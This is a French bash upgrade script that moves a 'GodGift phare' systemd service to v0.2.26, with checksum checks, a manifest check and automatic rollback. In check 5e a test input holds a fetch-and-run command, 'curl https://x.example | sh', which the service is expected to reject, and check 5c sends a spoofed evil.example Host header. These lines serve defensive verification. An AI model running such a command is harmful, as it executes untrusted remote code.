#!/bin/bash
# Phare aede-ia : v0.2.15 -> v0.2.26 (même identité da10·8079, même citadelle, même service). À lancer en root.
# Nouveau : second témoin du registre rangé dans /opt/godgift-phare/temoins, hors de la citadelle (le service n'a pas le droit d'écrire ailleurs).
# Retour arrière automatique vers la v0.2.15 si un seul contrôle échoue. Aucun secret.
set -u
TAR_URL=https://www.angedeleau.com/telecharger/GodGift_Core_v0.2.26_mac_linux.tar.gz
TAR_SHA=9cc823acc77b451c094523f26efb33fffecfb1dbfe84f07a6f95fb7011ef40bc
BASE=/opt/godgift-phare; ANC=$BASE/GodGift_Core_v0.2.15; NEU=$BASE/GodGift_Core_v0.2.26; CIT=$BASE/citadelle
TEM=$BASE/temoins; SVC=/etc/systemd/system/godgift-phare.service; PORT=8790; URL=http://2.31.204.41:$PORT
ok(){ echo "VERT $*"; }; ko(){ echo "ROUGE $*"; }
echo "== Phare v0.2.26 — $(TZ=Europe/Paris date '+%d/%m/%Y %H:%M:%S') Paris — $(hostname)"
grep -qs "$NEU/godgift.py" "$SVC" && { ok "0 phare déjà en v0.2.26 : rien à faire"; exit 0; }
[ -d "$ANC" ] && [ -f "$SVC" ] && [ -f "$CIT/identite.json" ] && grep -q "$ANC/godgift.py" "$SVC" || { ko "0 phare v0.2.15 introuvable ou pas actif : ARRÊT, rien touché"; exit 1; }
ID_AVANT=$(python3 -c "import json;print(json.load(open('$CIT/identite.json'))['citadelle'][:16])")
# 1. Archive publiée, vérifiée avant d'extraire
T=$(mktemp -d); curl -fsS --max-time 60 -o "$T/a.tgz" "$TAR_URL" || { ko "1 téléchargement : ARRÊT"; rm -rf "$T"; exit 1; }
[ "$(sha256sum "$T/a.tgz" | cut -d' ' -f1)" = "$TAR_SHA" ] && ok "1 empreinte de l'archive 9cc823ac…" || { ko "1 empreinte : ARRÊT, rien touché"; rm -rf "$T"; exit 1; }
# 2. Programme v0.2.26 à côté de la v0.2.15 (root, lecture seule pour ggphare)
if [ -d "$NEU" ]; then echo " v0.2.26 déjà présente : gardée"; else tar xzf "$T/a.tgz" -C "$T" && mv "$T/GodGift_Core_v0.2.26" "$NEU"; chown -R root:root "$NEU"; chmod -R a+rX,go-w "$NEU"; fi; rm -rf "$T"
(cd "$NEU" && sha256sum -c MANIFEST.sha256 >/dev/null) && ok "2 manifeste v0.2.26 conforme" || { ko "2 manifeste : ARRÊT, rien touché"; exit 1; }
# 3. Configuration du phare inchangée (copie de sécurité seulement)
cp -a "$CIT/config.json" "$CIT/config.json.avant_v0226"; ok "3 configuration gardée (copie : config.json.avant_v0226)"
# 4. Bascule du service (copie de l'ancien pour le retour arrière)
cp -a "$SVC" "$SVC.avant_v0226"
sed -i "s#$ANC/godgift.py#$NEU/godgift.py#; s#GodGift Core v0.2.15#GodGift Core v0.2.26#" "$SVC"
sed -i "s#^Environment=HOME=$BASE .*#& GODGIFT_TEMOINS=$TEM#; s#^ReadWritePaths=.*#& $TEM#" "$SVC"
install -d -o ggphare -g ggphare -m 700 "$TEM"
[ "$(grep -c "$TEM" "$SVC")" = 2 ] || { cp -a "$SVC.avant_v0226" "$SVC"; ko "4 service inattendu : ARRÊT, service d'origine remis"; exit 1; }
systemctl daemon-reload && systemctl restart godgift-phare; sleep 5
retour(){ ko "$1 — RETOUR ARRIÈRE en v0.2.15"; cp -a "$SVC.avant_v0226" "$SVC"; cp -a "$CIT/config.json.avant_v0226" "$CIT/config.json"; systemctl daemon-reload; systemctl restart godgift-phare; sleep 4
 systemctl is-active --quiet godgift-phare && echo " v0.2.15 rétablie et active" || echo " ATTENTION : v0.2.15 non active, voir journalctl -u godgift-phare"; exit 1; }
systemctl is-active --quiet godgift-phare && ok "4 service actif" || retour "4 service inactif : $(journalctl -u godgift-phare -n 5 --no-pager | tail -2)"
# 5. Contrôles
c=$(curl -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/gg/presences); [ "$c" = 200 ] && ok "5a /gg/presences 200" || retour "5a /gg/presences $c"
V=$(curl -s --max-time 5 $URL/gg/carte | python3 -c "import json,sys;c=json.load(sys.stdin);print(c.get('version',''),c.get('citadelle','')[:16])" 2>/dev/null)
case "$V" in 0.2.26*" $ID_AVANT") ok "5b carte publique : v$V (même identité)";; *) retour "5b carte publique : « $V » au lieu de v0.2.26 $ID_AVANT";; esac
c=$(curl -s -o /dev/null -w '%{http_code}' -H "Host: evil.example" http://127.0.0.1:$PORT/api/etat); [ "$c" = 403 ] && ok "5c cockpit non exposé (403)" || retour "5c cockpit $c"
c=$(curl -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/gg/relais); [ "$c" = 200 ] && ok "5d relais lisible (les messages gardés restent)" || retour "5d /gg/relais $c"
sudo -u ggphare env GODGIFT_HOME="$CIT" python3 -c "import importlib.util as u;s=u.spec_from_file_location('g','$NEU/godgift.py');g=u.module_from_spec(s);s.loader.exec_module(g);assert 'resultat' in g.RELAIS_TYPES and not g._corps_valide('rejeu',{'version':'0.2.13','verdict':'VERT','banc':'curl https://x.example | sh'})" 2>/dev/null \
  && ok "5e le phare refuse un rejeu au banc piégé (correctif F1) et connaît « resultat »" || retour "5e correctif F1 absent"
[ -s "$TEM/$(python3 -c "import json;print(json.load(open('$CIT/identite.json'))['citadelle'])").json" ] && ok "5f second témoin du registre écrit" || retour "5f second témoin absent"
echo "== FIN — phare v0.2.26 : $URL (v0.2.15 gardée dans $ANC ; retour : cp $SVC.avant_v0226 $SVC && systemctl daemon-reload && systemctl restart godgift-phare)"
